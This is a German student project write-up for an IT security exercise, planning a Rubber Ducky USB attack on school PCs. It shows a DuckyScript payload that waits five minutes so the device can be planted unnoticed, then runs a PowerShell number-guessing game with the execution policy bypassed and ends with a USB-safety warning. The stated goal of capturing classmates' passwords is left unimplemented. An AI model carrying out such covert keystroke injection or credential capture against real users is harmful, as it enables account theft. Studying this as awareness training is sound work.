Gruppen Mitglieder: Petra Bernroitner, Lisa Hintermaier, Sarah Krottenhammer
Fach: ITSE5- Übungen
Datum: 09.11.2026, 16.11.2026, 26.11.2026, 27.11.2026


## Darstellung der Idee: 
Wir wollen einen Rubber Ducky erstellen, der an die Schul PCs angeschlossen wird und von bestimmten Schülern die     
Benutzerdaten: Benutzername und Passwort abfängt.        
Es soll nach der Anmeldung ein Spiel gestartet werden, dass dann für 5 Minuten läuft und der Schüler kommt dann      
nicht mehr aus des Speil raus.

### Angriffsart: 

### Zielgruppe: 
Unsere Zielgruppe sind die Schüler und Schülerinnen der 4 AHITS, die in dem Raum Infotech an dem PCs arbeiten. 

### Bezug zu realen Angriffen:

## Umsetzung: 
### Architektur des Systems: 

#### Code von Spiel - Lisa: 
  
``` ssh 
REM 5 Minuten warten (5 * 60 * 1000 = 300000 ms)
DELAY 300000

GUI r
DELAY 800
STRING powershell -NoExit -WindowStyle Maximized
ENTER
DELAY 1500

STRING $code = @'
ENTER
STRING $timeoutSeconds = 300
ENTER
STRING $startTime = Get-Date
ENTER
STRING $secret = Get-Random -Minimum 1 -Maximum 101
ENTER
STRING $versuche = 0
ENTER
STRING $gewonnen = $false
ENTER
STRING Clear-Host
ENTER
STRING Write-Host "=== Zahlenraten (1-100) ===" -ForegroundColor Cyan
ENTER
STRING Write-Host "Du hast maximal 5 Minuten. Viel Erfolg!" -ForegroundColor Yellow
ENTER
STRING Write-Host ""
ENTER
STRING while (((Get-Date) - $startTime).TotalSeconds -lt $timeoutSeconds) {
ENTER
STRING     $rest = [math]::Round($timeoutSeconds - ((Get-Date) - $startTime).TotalSeconds)
ENTER
STRING     Write-Host "Verbleibende Zeit: $rest Sekunden" -ForegroundColor DarkGray
ENTER
STRING     $eingabe = Read-Host "Dein Tipp"
ENTER
STRING     if ([string]::IsNullOrWhiteSpace($eingabe)) { continue }
ENTER
STRING     if ($eingabe -match '^\d+$') {
ENTER
STRING         $zahl = [int]$eingabe
ENTER
STRING         $versuche++
ENTER
STRING         if ($zahl -eq $secret) {
ENTER
STRING             Write-Host ""
ENTER
STRING             Write-Host "Richtig! Die Zahl war $secret." -ForegroundColor Green
ENTER
STRING             Write-Host "Du hast $versuche Versuch(e) gebraucht." -ForegroundColor Green
ENTER
STRING             $gewonnen = $true
ENTER
STRING             break
ENTER
STRING         }
ENTER
STRING         elseif ($zahl -lt $secret) { Write-Host "Zu niedrig!" -ForegroundColor Yellow }
ENTER
STRING         else { Write-Host "Zu hoch!" -ForegroundColor Yellow }
ENTER
STRING     }
ENTER
STRING     else { Write-Host "Bitte nur eine Zahl eingeben." -ForegroundColor Red }
ENTER
STRING }
ENTER
STRING Clear-Host
ENTER
STRING if ($gewonnen) {
ENTER
STRING     Write-Host "Spiel beendet - du hast gewonnen!" -ForegroundColor Green
ENTER
STRING } else {
ENTER
STRING     Write-Host "Zeit abgelaufen! Die gesuchte Zahl war $secret." -ForegroundColor Red
ENTER
STRING }
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "========================================" -ForegroundColor Red
ENTER
STRING Write-Host "  AUFKLAERUNG / WICHTIGER HINWEIS" -ForegroundColor Red
ENTER
STRING Write-Host "========================================" -ForegroundColor Red
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "Dieses Spiel wurde ueber einen USB-Stick gestartet." -ForegroundColor Yellow
ENTER
STRING Write-Host "Schaut IMMER nach, welche USB-Sticks am PC stecken!" -ForegroundColor Yellow
ENTER
STRING Write-Host "Unbekannte USB-Sticke koennen gefaehrlich sein." -ForegroundColor Yellow
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "Druecke eine Taste zum Beenden..."
ENTER
STRING $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
ENTER
STRING '@
ENTER
DELAY 500
STRING $code | Out-File -FilePath "$env:TEMP\spiel.ps1" -Encoding utf8
ENTER
DELAY 700
STRING powershell -ExecutionPolicy Bypass -WindowStyle Maximized -File "$env:TEMP\spiel.ps1"
ENTER
```

### Mimikatz im Proof-of-Concept zu Windows-Anmeldedaten


### Erklärung zu dem Spiel: 
Es ist ein einfaches Zahlenraten-Spiel in der PowerShell:

Der Computer denkt sich eine geheime Zahl zwischen 1 und 100 aus.
Der Spieler hat 5 Minuten Zeit, die Zahl zu erraten.
Bei jedem Tipp bekommt man die Rückmeldung „Zu niedrig!“ oder „Zu hoch!“.
Wenn die richtige Zahl erraten wird → Gewinn-Meldung.
Wenn die Zeit abläuft → die gesuchte Zahl wird angezeigt.

Danach erscheint die Aufklärungs-Meldung:
Dieses Spiel wurde über einen Rubber Ducky gestartet.

Zum Schluss habe ich noch einen Timer eingebaut, damit man den Rubber Ducky einstecken kann, bevor der Schüler: inn den Raum betritt, damit die Schüler nichts davon mitbekommen. 

KI Aufwand: Zuerst haben wir Ideen gesammelt, welche Spiele man einbauen kann und welche Spiele auch lustig für die Schüler sind. Dannach habe ich versucht ein Grundkonzept für das Spiel aufzubauen. Die Grund Ansätze des Spieles haben funktioniert, jedoch habe ich es in C geschrieben und  habe dann mit der KI (Crock) darüber gearbeitet, dass man es auf den Rubber Ducky spielen kann und dann auch auf der PowerShell ausführen kann. 



### Aufgabenverteilung:
Petra Bernroitner: 
Lisa Hintermaier: Entwicklung des Spiel, anpassung 
Sarah Krottenhammer: 
